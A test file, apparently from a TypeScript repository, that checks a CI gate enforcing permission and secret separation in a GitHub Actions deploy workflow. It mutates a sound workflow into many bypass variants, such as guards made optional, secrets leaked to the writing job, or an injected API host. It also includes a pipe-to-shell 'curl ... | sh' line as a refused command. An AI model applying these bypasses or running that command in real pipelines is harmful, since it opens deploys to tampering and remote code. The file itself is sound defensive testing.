import { describe, it, expect } from "vitest";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from "node:fs";
import { readFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { checkWorkflow, main } from "./check-deploy-workflow.js";

/**
 * The gate that pins the permission split in the workflow that ships
 * production, tested in both directions.
 *
 * Asserting only that the committed file passes would be half a test: it goes
 * green for a gate that has been quietly weakened into accepting everything,
 * which is the failure mode this repository has already recorded more than once.
 * Every rule below therefore has a fixture that must FAIL it.
 */

const ROOT = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  "../..",
);
const COMMITTED = readFileSync(
  path.join(ROOT, ".github/workflows/deploy.yml"),
  "utf8",
);

/** A minimal workflow with the property intact, to mutate per case. */
const SOUND = `
name: Deploy
permissions:
  contents: read
jobs:
  deploy:
    if: github.ref == 'refs/heads/main'
    permissions:
      contents: read
    steps:
      - run: pnpm --filter @workspace/scripts run check:deploy-workflow
      - name: Check the deploy credential is present
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: |
          if [ -z "$RENDER_API_KEY" ]; then
            echo "::error::RENDER_API_KEY repository secret is not set. Add it in Settings > Secrets and variables > Actions."
            exit 1
          fi
      - name: Refuse to deploy a commit that is no longer the tip
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/deploy-commit-guard.mjs
      - name: deploy the api
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"
      - name: deploy the web
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/render-deploy.sh "$WEB_SERVICE_ID" web "$GITHUB_SHA"
  tag:
    needs: deploy
    if: always() && needs.deploy.result != 'skipped' && github.ref == 'refs/heads/main'
    permissions:
      contents: write
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Name this release
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs
`;

const rules = (source: string): string[] =>
  checkWorkflow(source).failures.map((f) => f.rule);

/**
 * A fixture derived from SOUND, asserting that it actually changed.
 *
 * EVERY mutation goes through this. Without it a `replace` whose anchor stopped
 * matching returns the string unchanged, the "broken" fixture passes the gate,
 * and the test fails with a message about the rule rather than about its own
 * anchor. That is not hypothetical: adding the guard step to SOUND made three
 * anchors in this file ambiguous or absent at once, and two of the three
 * mutations silently landed on the wrong job while still changing something.
 */
const mutate = (from: string | RegExp, to: string): string => {
  const broken = SOUND.replace(from, to);
  expect(broken).not.toBe(SOUND);
  return broken;
};

describe("the committed workflow", () => {
  it("passes", () => {
    const { failures, jobsChecked } = checkWorkflow(COMMITTED);
    expect(failures).toEqual([]);
    expect(jobsChecked).toBeGreaterThanOrEqual(2);
  });

  it("exits 0 as a process", () => {
    expect(main(ROOT, () => {})).toBe(0);
  });
});

describe("the fixture itself", () => {
  // Without this, every assertion below could be passing because the fixture is
  // broken in some unrelated way rather than because of the mutation.
  it("passes before anything is changed", () => {
    expect(rules(SOUND)).toEqual([]);
  });
});

describe("it catches the split being undone", () => {
  // THE PROPERTY. Giving the deploying job write access is the single change
  // this file exists to prevent, and it is a two-line edit.
  it("refuses write access on the job that holds the hosting key", () => {
    const broken = mutate(
      `  deploy:
    if: github.ref == 'refs/heads/main'
    permissions:
      contents: read`,
      `  deploy:
    if: github.ref == 'refs/heads/main'
    permissions:
      contents: write`,
    );
    expect(rules(broken)).toContain(
      "the deploying job cannot write to this repository",
    );
  });

  it("refuses a deploying job that inherits its permissions", () => {
    const broken = mutate(
      `  deploy:
    if: github.ref == 'refs/heads/main'
    permissions:
      contents: read
`,
      `  deploy:
    if: github.ref == 'refs/heads/main'
`,
    );
    expect(rules(broken)).toContain(
      "the deploying job states its own permissions",
    );
  });

  it("refuses extra scopes on the deploy job, not only write", () => {
    // Anchored on the permissions block alone. Anchoring it on the first step
    // as well made it drift three times as steps were added and reordered, and
    // each time the mutation became a no-op that only the shared `mutate`
    // guard caught.
    const broken = mutate(
      `  deploy:
    if: github.ref == 'refs/heads/main'
    permissions:
      contents: read`,
      `  deploy:
    if: github.ref == 'refs/heads/main'
    permissions:
      contents: read
      packages: read`,
    );
    expect(rules(broken)).toContain("the deploy job is read-only");
  });

  // A secret nested deeper than a top-level step key is still a secret in a job
  // that can write here, so the scan walks the whole structure.
  it("finds the hosting key however deeply it is nested", () => {
    const broken = mutate(
      `      - uses: actions/checkout@v4`,
      `      - name: sneaky
        with:
          args:
            - \${{ secrets.RENDER_API_KEY }}
      - uses: actions/checkout@v4`,
    );
    expect(rules(broken)).toContain("the tag job holds no secret at all");
  });
});

describe("it catches the hosting key moving somewhere else", () => {
  // PROVEN BEFORE IT WAS FIXED: this exact workflow returned zero failures,
  // because the scan read `steps` only. A job-level env block holds the key
  // just as effectively and sits outside `steps`, so the gate that exists to
  // refuse the combination accepted it.
  it("refuses the hosting key in a job-level env, not only in a step", () => {
    const broken = mutate(
      `    permissions:
      contents: write
    steps:
      - uses: actions/checkout@v4`,
      `    permissions:
      contents: write
    env:
      RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
    steps:
      - uses: actions/checkout@v4`,
    );
    const found = rules(broken);
    expect(found).toContain(
      "the deploying job cannot write to this repository",
    );
    expect(found).toContain("the tag job holds no secret at all");
  });

  it("refuses the hosting key in a job-level env on the deploy job too", () => {
    const broken = mutate(
      `    permissions:
      contents: read
    steps:`,
      `    permissions:
      contents: write
    env:
      RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
    steps:`,
    );
    // The fixture really did change, so a silently failed replacement cannot
    // make this pass by leaving a sound workflow in place.
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the deploying job cannot write to this repository",
    );
  });
});

describe("it catches the deploy job losing its branch guard", () => {
  // `workflow_dispatch` lets the caller pick any ref, and the deploy pins the
  // host to that ref's commit. Without this condition the "Run workflow" button
  // is a one-click production release of whichever branch is selected.
  it("refuses a deploy job with no condition", () => {
    const broken = mutate(
      `  deploy:
    if: github.ref == 'refs/heads/main'
    permissions:`,
      `  deploy:
    if: always()
    permissions:`,
    );
    expect(rules(broken)).toContain(
      "the deploy job only runs on the default branch",
    );
  });

  it("accepts the committed spelling of the guard", () => {
    // The committed fixture already carries it, so this asserts the rule does
    // not fire on the shape the repository actually has.
    const withGuard = SOUND;
    expect(rules(withGuard)).not.toContain(
      "the deploy job only runs on the default branch",
    );
  });
});

describe("it catches the tag job losing its guards", () => {
  it("refuses a tag job that cannot write", () => {
    const broken = mutate(
      `    permissions:
      contents: write`,
      `    permissions:
      contents: read`,
    );
    expect(rules(broken)).toContain(
      "the tag job holds exactly the write it needs",
    );
  });

  it("refuses another secret in the tag job", () => {
    // QUALIFIED BY THE COMMAND BELOW IT. The freshness guard in the deploy
    // job also passes `github.token`, so the bare line is no longer unique and
    // `replace` took the first one: the mutation landed on the deploy job and
    // this test stopped exercising the tag job at all while still mutating
    // something.
    const broken = mutate(
      `          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
      `          GITHUB_TOKEN: \${{ github.token }}
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: node scripts/release-tag.mjs`,
    );
    expect(rules(broken)).toContain("the tag job holds no secret at all");
  });

  // `always()` alone fires when the deploy was skipped by its own branch guard,
  // which would try to name a deploy that never happened.
  it("refuses a condition with no skipped guard", () => {
    const broken = mutate(
      `    if: always() && needs.deploy.result != 'skipped' && github.ref == 'refs/heads/main'`,
      `    if: always() && github.ref == 'refs/heads/main'`,
    );
    expect(rules(broken)).toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });

  it("refuses a tag job with no condition at all", () => {
    const broken = mutate(
      `    if: always() && needs.deploy.result != 'skipped' && github.ref == 'refs/heads/main'
`,
      ``,
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });

  // The checkout default is to persist credentials, and here the credential can
  // write. Deleting one line leaves it in the workspace.
  it("refuses a checkout that persists credentials", () => {
    const broken = mutate(
      `        with:
          persist-credentials: false`,
      ``,
    );
    expect(rules(broken)).toContain("the tag job leaves no credential behind");
  });

  it("refuses persist-credentials set to true outright", () => {
    const broken = mutate(
      `          persist-credentials: false`,
      `          persist-credentials: true`,
    );
    expect(rules(broken)).toContain("the tag job leaves no credential behind");
  });

  it("refuses a tag job that never checks out", () => {
    const broken = mutate(
      `      - uses: actions/checkout@v4
        with:
          persist-credentials: false
`,
      ``,
    );
    expect(rules(broken)).toContain("the tag job checks out");
  });
});

describe("a condition cannot be nullified either", () => {
  // The inversion was fixed and the NULLIFICATION was not: requiring the exact
  // text as a SUBSTRING still accepted
  // `github.ref == 'refs/heads/main' || true`, which contains it and is always
  // true. Three review passes landed on this one rule and the first two fixes
  // were both too weak. The whole expression has to match. (review: codex)
  it.each([[" || true"], [" || github.event_name == 'workflow_dispatch'"]])(
    "refuses the deploy guard with%s appended",
    (suffix) => {
      const broken = mutate(
        "    if: github.ref == 'refs/heads/main'\n    permissions:\n      contents: read",
        `    if: github.ref == 'refs/heads/main'${suffix}\n    permissions:\n      contents: read`,
      );
      expect(broken).not.toBe(SOUND);
      expect(rules(broken)).toContain(
        "the deploy job only runs on the default branch",
      );
    },
  );

  it("refuses the tag guard with a disjunction appended", () => {
    const broken = mutate(
      "&& github.ref == 'refs/heads/main'",
      "&& github.ref == 'refs/heads/main' || true",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });

  it("refuses a tag guard naming a different branch", () => {
    const broken = mutate(
      "&& github.ref == 'refs/heads/main'",
      "&& github.ref == 'refs/heads/evil'",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });
});

describe("a secret declared workflow-wide reaches every job", () => {
  // The same bypass as the job-level one, ONE LEVEL FURTHER UP. Workflow-level
  // `env` is inherited by every job and lives outside every job object, so
  // scanning jobs alone could not see it, and one block at the top would hand
  // the hosting key to the job that can write here. (review: codex)
  it("refuses the hosting key declared at workflow level", () => {
    const broken = mutate(
      "permissions:\n  contents: read\njobs:",
      "permissions:\n  contents: read\nenv:\n  RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}\njobs:",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the hosting key is scoped to the job that deploys",
    );
  });

  it("refuses ANY secret declared at workflow level", () => {
    const broken = mutate(
      "permissions:\n  contents: read\njobs:",
      "permissions:\n  contents: read\nenv:\n  SOMETHING: \${{ secrets.SOMETHING }}\njobs:",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain("no secret is declared workflow-wide");
  });
});

describe("a secret can hide in either syntax", () => {
  it.each([
    ['          EXTRA: \${{ secrets["EXTRA_SECRET"] }}'],
    ["          EXTRA: \${{ secrets['EXTRA_SECRET'] }}"],
    ["          EXTRA: \${{ secrets.EXTRA_SECRET }}"],
  ])("refuses %s in the tag job", (line) => {
    // Qualified for the same reason as above: the guard step carries the same
    // token line, and an unqualified anchor mutates the wrong job.
    const broken = mutate(
      `          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
      `          GITHUB_TOKEN: \${{ github.token }}\n${line}
        run: node scripts/release-tag.mjs`,
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain("the tag job holds no secret at all");
  });
});

describe("it notices a job going missing", () => {
  it.each([["deploy"], ["tag"]])(
    "refuses a workflow with no %s job",
    (name) => {
      const broken = mutate(
        new RegExp(`\\n  ${name}:[\\s\\S]*?(?=\\n  [a-z]+:|$)`),
        "",
      );
      expect(rules(broken)).toContain("both jobs exist");
    },
  );
});

describe("an unexpected action in the tag job", () => {
  it.each([
    ["      - uses: pnpm/action-setup@v4"],
    ["      - uses: some/third-party-action@v1"],
  ])("refuses %s", (step) => {
    const broken = mutate(
      "      - uses: actions/checkout@v4",
      `${step}\n      - uses: actions/checkout@v4`,
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the tag job uses only the actions it needs",
    );
  });

  it("accepts the two actions the job actually needs", () => {
    const withSetup = mutate(
      "      - uses: actions/checkout@v4",
      "      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4",
    );
    expect(rules(withSetup)).not.toContain(
      "the tag job uses only the actions it needs",
    );
  });
});

describe("a condition cannot satisfy the rule by inverting it", () => {
  // BOTH of these rules used to be substring checks, and both accepted the
  // expression that DISABLES them: `github.ref != 'refs/heads/main'` contains
  // `refs/heads/main`, and `needs.deploy.result == 'skipped'` contains
  // `skipped`. The branch guard is the worse one, because it is the only thing
  // between a manual run on a feature branch and a production release.
  // (review: adversarial pass)
  it("refuses an INVERTED branch guard on the deploy job", () => {
    const broken = mutate(
      "github.ref == 'refs/heads/main'\n    permissions:\n      contents: read",
      "github.ref != 'refs/heads/main'\n    permissions:\n      contents: read",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the deploy job only runs on the default branch",
    );
  });

  it("refuses an INVERTED skipped guard on the tag job", () => {
    const broken = mutate(
      "needs.deploy.result != 'skipped'",
      "needs.deploy.result == 'skipped'",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });

  // Reformatting must not defeat it either, in the other direction: the real
  // file may gain or lose spaces and stay correct.
  it("accepts the guards written with different spacing", () => {
    const respaced = mutate(
      "needs.deploy.result != 'skipped'",
      "needs.deploy.result   !=   'skipped'",
    );
    // A no-op replace would make this pass vacuously, which is the same trap
    // already guarded against in the fixtures above. (review: CodeRabbit)
    expect(respaced).not.toBe(SOUND);
    expect(rules(respaced)).not.toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });
});

describe("the tag job's other invariants", () => {
  // Deleting one line would run this job in PARALLEL with the deploy, which
  // makes every guard above vacuous, and nothing read it.
  it("refuses a tag job that does not wait for the deploy", () => {
    const broken = mutate("    needs: deploy\n", "");
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain("the tag job waits for the deploy");
  });

  it("refuses a tag job with no branch guard of its own", () => {
    const broken = mutate(
      " && github.ref == 'refs/heads/main'\n    permissions:\n      contents: write",
      "\n    permissions:\n      contents: write",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });

  // EXACTLY contents: write. The earlier rule asked only whether it was among
  // the entries, so a materially wider posture on the one job that can write
  // here read as sound.
  it("refuses extra write scopes alongside contents", () => {
    const broken = mutate(
      `    permissions:
      contents: write`,
      `    permissions:
      contents: write
      id-token: write`,
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain(
      "the tag job holds exactly the write it needs",
    );
  });

  // A second checkout with the defaults leaves a write-scoped credential in the
  // workspace, which is the thing the rule is named for. `find` could not see
  // it: first match wins.
  it("refuses a SECOND checkout that persists credentials", () => {
    const broken = mutate(
      `      - name: Name this release
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
      `      - uses: actions/checkout@v4
      - name: Name this release
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain("the tag job leaves no credential behind");
  });

  it("refuses a tag job that never runs the release script", () => {
    const broken = mutate(
      `      - name: Name this release
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
      "      - run: echo nothing",
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain("the tag job runs the release script");
  });

  // Installing dependencies runs their lifecycle scripts, in the one job that
  // holds write access to this repository. The documentation claimed this was
  // enforced before anything enforced it.
  // An ALLOWLIST, not a denylist of installer spellings. A denylist is a guess
  // about what somebody will type, and three of these got past one: the short
  // forms, and `npm --prefix scripts install`, whose words are not adjacent.
  // The job that can write here runs one command and uses two actions, so
  // saying exactly that is both shorter and complete.
  it.each([
    ["      - run: pnpm install --frozen-lockfile"],
    ["      - run: pnpm i --frozen-lockfile"],
    ["      - run: npm i"],
    ["      - run: yarn add something"],
    ["      - run: corepack enable"],
    ["      - run: npm --prefix scripts install"],
    ["      - run: npm ci"],
    ["      - run: curl https://example.com/x.sh | sh"],
  ])("refuses the command %s in the tag job", (step) => {
    const broken = mutate(
      `      - name: Name this release
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
      `${step}\n      - name: Name this release
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
    );
    expect(broken).not.toBe(SOUND);
    expect(rules(broken)).toContain("the tag job runs nothing else");
  });
});

describe("a run that checked nothing is not a pass", () => {
  // The failure this whole class of gate keeps repeating: reading nothing and
  // exiting 0, which is indistinguishable from having proven everything.
  it("exits 2 when the file cannot be read", () => {
    expect(main(path.join(ROOT, "no-such-directory"), () => {})).toBe(2);
  });

  it("reports zero jobs checked for a workflow with none", () => {
    const { jobsChecked, failures } = checkWorkflow("name: Deploy\n");
    expect(jobsChecked).toBe(0);
    expect(failures.map((f) => f.rule)).toContain("has jobs");
  });

  it("reports zero jobs checked for something that is not YAML", () => {
    const { jobsChecked } = checkWorkflow("jobs: [unclosed\n  - {");
    expect(jobsChecked).toBe(0);
  });

  // THE SECOND EXIT-2 PATH, which the file-missing test does not reach. Found
  // by mutation: turning this branch into a 0 left all twenty assertions green,
  // because one test called `checkWorkflow` directly and the other exercised
  // the unreadable-file branch instead. A gate that reads a real file, finds no
  // jobs in it, and reports success is the precise failure this file exists to
  // prevent, so it needs a fixture that goes all the way through `main`.
  it("exits 2 when the file is readable but declares no jobs", () => {
    const dir = mkdtempSync(path.join(os.tmpdir(), "deploy-workflow-gate-"));
    try {
      mkdirSync(path.join(dir, ".github/workflows"), { recursive: true });
      writeFileSync(
        path.join(dir, ".github/workflows/deploy.yml"),
        "name: Deploy\npermissions:\n  contents: read\n",
      );
      const messages: string[] = [];
      expect(main(dir, (m) => messages.push(m))).toBe(2);
      expect(messages.join("\n")).toContain("examined no jobs");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("exits 1, not 2, when it read jobs and found a real problem", () => {
    const dir = mkdtempSync(path.join(os.tmpdir(), "deploy-workflow-gate-"));
    try {
      mkdirSync(path.join(dir, ".github/workflows"), { recursive: true });
      writeFileSync(
        path.join(dir, ".github/workflows/deploy.yml"),
        mutate(
          `    permissions:
      contents: read
    steps:`,
          `    permissions:
      contents: write
    steps:`,
        ),
      );
      expect(main(dir, () => {})).toBe(1);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("distinguishes nothing-checked from a real failure", () => {
    // Exit 1 is "read the file, found a problem". Exit 2 is "could not check".
    // Collapsing them loses the only signal that separates a broken gate from a
    // broken workflow.
    const messages: string[] = [];
    expect(
      main(path.join(ROOT, "no-such-directory"), (m) => messages.push(m)),
    ).toBe(2);
    expect(messages.join("\n")).toContain("could not read");
  });
});

describe("the step that refuses a superseded commit", () => {
  /**
   * The deploy pins the host to `$GITHUB_SHA`, which is fixed when the RUN is
   * created. So a re-run of an older run ships that commit unless one step
   * refuses first, and every mutation below is a way for that step to be
   * present and do nothing. "A step with the right name exists" is the version
   * of this rule that catches none of them.
   */
  const GUARD = `      - name: Refuse to deploy a commit that is no longer the tip
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/deploy-commit-guard.mjs
`;
  const API = `      - name: deploy the api
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"
`;
  const WEB = `      - name: deploy the web
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/render-deploy.sh "$WEB_SERVICE_ID" web "$GITHUB_SHA"
`;

  // Every fixture below is derived from SOUND by string surgery, so a fixture
  // that silently failed to change would pass by accident. Asserted, not hoped.

  it("notices the step being deleted outright", () => {
    expect(rules(mutate(GUARD, ""))).toContain(
      "the deploy job refuses a superseded commit",
    );
  });

  // The bypass this repository has already paid for three times on the two
  // conditions in this same file. Appending anything to a command that must be
  // able to fail makes it unable to fail, and a substring check cannot see it.
  it("notices the command being made unable to fail", () => {
    expect(
      rules(
        mutate(
          "run: node scripts/deploy-commit-guard.mjs",
          "run: node scripts/deploy-commit-guard.mjs || true",
        ),
      ),
    ).toContain("the deploy job refuses a superseded commit");
  });

  // The other half of that: a step is disabled by being allowed to fail, and
  // then the job carries on to the deploy with nothing having been checked.
  it("notices the step being allowed to fail", () => {
    expect(
      rules(
        mutate(
          "        run: node scripts/deploy-commit-guard.mjs",
          "        continue-on-error: true\n        run: node scripts/deploy-commit-guard.mjs",
        ),
      ),
    ).toContain("nothing makes a required step optional");
  });

  // AN EXPRESSION, not just a literal. Both rules are written as
  // `!== undefined` rather than `=== true`, and nothing proved that was
  // deliberate: tightening either one to a literal comparison left the whole
  // suite green, while `continue-on-error: ${{ ... }}` would then walk past it.
  // (review: testing, by mutation)
  it.each([
    ["continue-on-error", "nothing makes a required step optional"],
    ["if", "nothing makes a required step optional"],
  ])("notices %s given as an expression rather than a literal", (key, rule) => {
    const broken = mutate(
      "        run: node scripts/deploy-commit-guard.mjs",
      `        ${key}: \${{ github.event_name == 'push' }}\n        run: node scripts/deploy-commit-guard.mjs`,
    );
    expect(rules(broken)).toContain(rule);
  });

  it("notices a condition that could skip it", () => {
    expect(
      rules(
        mutate(
          "        run: node scripts/deploy-commit-guard.mjs",
          "        if: false\n        run: node scripts/deploy-commit-guard.mjs",
        ),
      ),
    ).toContain("nothing makes a required step optional");
  });

  // A rename is free and must stay free. A rule keyed on the step's NAME would
  // be disarmed by an ordinary tidy-up, which is why this one reads the command.
  it("does not care what the step is called", () => {
    const renamed = mutate(
      "- name: Refuse to deploy a commit that is no longer the tip",
      "- name: freshness check",
    );
    expect(rules(renamed)).toEqual([]);
  });

  it("notices a second copy, which makes the position ambiguous", () => {
    expect(rules(mutate(GUARD, GUARD + GUARD))).toContain(
      "the deploy job refuses a superseded commit",
    );
  });

  // Position is the point. A guard that runs after the API has shipped and
  // migrated has verified nothing that had not already happened.
  it("notices it running after the api deploy", () => {
    const moved = mutate(GUARD + API, API + GUARD);
    expect(rules(moved)).toContain(
      "nothing reaches the hosting service before the guard",
    );
  });

  // BEFORE EVERY DEPLOY, not before the first one. Wedged between the two it
  // would pass a check written as "precedes the first deploy step", while
  // production had already changed.
  it("notices it running between the two deploys", () => {
    const moved = mutate(GUARD + API + WEB, API + GUARD + WEB);
    expect(rules(moved)).toContain(
      "nothing reaches the hosting service before the guard",
    );
  });

  // On a private repository an unauthenticated read is a 404, so dropping the
  // token does not disable the guard loudly. It makes it exit 2 on every run,
  // which reads as a broken deploy rather than as a missing credential.
  it("notices the token being dropped", () => {
    expect(
      rules(
        mutate(
          "          GITHUB_TOKEN: \${{ github.token }}\n        run: node scripts/deploy-commit-guard.mjs",
          "        run: node scripts/deploy-commit-guard.mjs",
        ),
      ),
    ).toContain("the guard can read the branch it checks");
  });

  // It runs before anything is deployed and needs nothing from the hosting
  // account, so the key appearing here is the permission split leaking into one
  // more step.
  it("notices the hosting key being handed to it", () => {
    expect(
      rules(
        mutate(
          "          GITHUB_TOKEN: \${{ github.token }}\n        run: node scripts/deploy-commit-guard.mjs",
          "          GITHUB_TOKEN: \${{ github.token }}\n          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}\n        run: node scripts/deploy-commit-guard.mjs",
        ),
      ),
    ).toContain("the guard holds no hosting credential");
  });

  // The guard validates $GITHUB_SHA. If a deploy command stops passing that
  // value, the guard is still green and is checking something nothing ships.
  it.each([
    ['./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"', "api"],
    ['./scripts/render-deploy.sh "$WEB_SERVICE_ID" web "$GITHUB_SHA"', "web"],
  ])(
    "notices the %s deploy no longer pinning the commit it checked",
    (command) => {
      const broken = mutate(command, command.replace(' "$GITHUB_SHA"', ""));
      expect(rules(broken)).toContain(
        "the deploy job deploys the commit the guard checked",
      );
    },
  );
});

describe("the ways a green gate could still let a stale commit through", () => {
  // Every case here was found by cross-model review AFTER the first version of
  // these rules passed its own tests. That is the point of the block: the
  // earlier rules were all true and all bypassable.
  const GUARD = `      - name: Refuse to deploy a commit that is no longer the tip
        env:
          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/deploy-commit-guard.mjs
`;
  const API = `      - name: deploy the api
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"
`;

  // The window is the whole argument for the step's position. A slow step
  // between the answer and the deploy reopens exactly what it closed.
  it("notices a step inserted between the guard and the deploy", () => {
    const wedged = mutate(
      GUARD + API,
      GUARD + `      - name: something slow\n        run: sleep 600\n` + API,
    );
    expect(rules(wedged)).toContain(
      "nothing runs between the guard and the deploy",
    );
  });

  // A subset check passes here. The extra call can pin any commit it likes and
  // the guard validated none of it.
  it("notices a third deploy call the guard never validated", () => {
    const extra = mutate(
      API,
      API +
        `      - name: deploy something else\n        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$SOME_OTHER_SHA"\n`,
    );
    expect(rules(extra)).toContain(
      "the deploy job deploys the commit the guard checked",
    );
  });

  // The bypass that made the token rule worthless: the rule scanned every
  // string in the step, and the step's NAME is one of them.
  it("notices the token env deleted even when the step name mentions it", () => {
    const renamedAway = mutate(
      GUARD,
      `      - name: read github.token and check the tip
        run: node scripts/deploy-commit-guard.mjs
`,
    );
    expect(rules(renamedAway)).toContain(
      "the guard can read the branch it checks",
    );
  });

  // Pointing the api base anywhere turns the refusal into an approval: any host
  // that answers with the run's own sha reads as "you are the tip".
  it("notices an api base injected into the guard's environment", () => {
    const injected = mutate(
      "          GITHUB_TOKEN: \${{ github.token }}\n        run: node scripts/deploy-commit-guard.mjs",
      "          GITHUB_TOKEN: \${{ github.token }}\n          GITHUB_API_URL: https://example.test\n        run: node scripts/deploy-commit-guard.mjs",
    );
    expect(rules(injected)).toContain(
      "the guard's environment is the runner's",
    );
  });

  // A bare `github.token` is literal text inside an env block, so the guard
  // would send it verbatim and answer 401 on every run.
  it("notices the token written in the form that does not evaluate", () => {
    const broken = mutate(
      "          GITHUB_TOKEN: \${{ github.token }}",
      "          GITHUB_TOKEN: github.token",
    );
    expect(rules(broken)).toContain("the guard can read the branch it checks");
  });

  // The scopes the step INHERITS. Setting these one level up passed a rule that
  // only read the step's own block, while making every comparison abort.
  it.each([
    [
      "the deploy job",
      `  deploy:
    if: github.ref == 'refs/heads/main'`,
      `  deploy:
    env:
      DEPLOY_GUARD_TEST: '1'
      DEPLOY_GUARD_TIMEOUT_MS: '1'
    if: github.ref == 'refs/heads/main'`,
    ],
    [
      "the workflow",
      `name: Deploy
permissions:`,
      `name: Deploy
env:
  GITHUB_API_URL: https://example.test
permissions:`,
    ],
  ])("notices guard tunables inherited from %s", (_where, from, to) => {
    expect(rules(mutate(from, to))).toContain(
      "the guard's environment is the runner's",
    );
  });

  // A shell override can exit 0 without ever running the command, while the
  // exact-command rule still sees the right text.
  it("notices a custom shell that need not run the command", () => {
    const broken = mutate(
      "        run: node scripts/deploy-commit-guard.mjs",
      "        shell: bash -c 'exit 0' -- {0}\n        run: node scripts/deploy-commit-guard.mjs",
    );
    expect(rules(broken)).toContain("nothing makes a required step optional");
  });

  // A job container's env reaches its run steps, and is a third scope.
  it("notices guard tunables inherited from a job container", () => {
    const broken = mutate(
      `  deploy:
    if: github.ref == 'refs/heads/main'`,
      `  deploy:
    container:
      image: node:22
      env:
        DEPLOY_GUARD_TEST: '1'
        DEPLOY_GUARD_TIMEOUT_MS: '1'
    if: github.ref == 'refs/heads/main'`,
    );
    expect(rules(broken)).toContain("the guard's environment is the runner's");
  });

  // The secrets context referenced WHOLE, which matches neither of the two
  // property spellings the earlier rule knew.
  it.each([
    [
      "the workflow",
      `name: Deploy
permissions:`,
      `name: Deploy
env:
  ALL: \${{ toJSON(secrets) }}
permissions:`,
      "no secret is declared workflow-wide",
    ],
    [
      "the deploy job",
      `  deploy:
    if: github.ref == 'refs/heads/main'`,
      `  deploy:
    env:
      ALL: \${{ toJSON(secrets) }}
    if: github.ref == 'refs/heads/main'`,
      "no secret is declared job-wide",
    ],
  ])(
    "notices the whole secrets context at %s level",
    (_where, from, to, rule) => {
      expect(rules(mutate(from, to))).toContain(rule);
    },
  );

  // Context names are case-insensitive in Actions, so every one of these
  // evaluates. A case-sensitive pattern reported clean on all three.
  it.each([
    ["${{ SECRETS.FOO }}"],
    ["${{ Secrets.Foo }}"],
    ["${{ toJSON(SECRETS) }}"],
  ])("notices %s at job level whatever its case", (value) => {
    const broken = mutate(
      `  deploy:\n    if: github.ref == 'refs/heads/main'`,
      `  deploy:\n    env:\n      ALL: ${value}\n    if: github.ref == 'refs/heads/main'`,
    );
    expect(rules(broken)).toContain("no secret is declared job-wide");
  });

  it("notices a mixed-case secret in the tag job", () => {
    const broken = mutate(
      `          GITHUB_TOKEN: \${{ github.token }}
        run: node scripts/release-tag.mjs`,
      `          GITHUB_TOKEN: \${{ github.token }}
          EXTRA: \${{ SECRETS.EXTRA }}
        run: node scripts/release-tag.mjs`,
    );
    expect(rules(broken)).toContain("the tag job holds no secret at all");
  });

  // The looser match must not fire on prose, which is why it also requires the
  // expression delimiter.
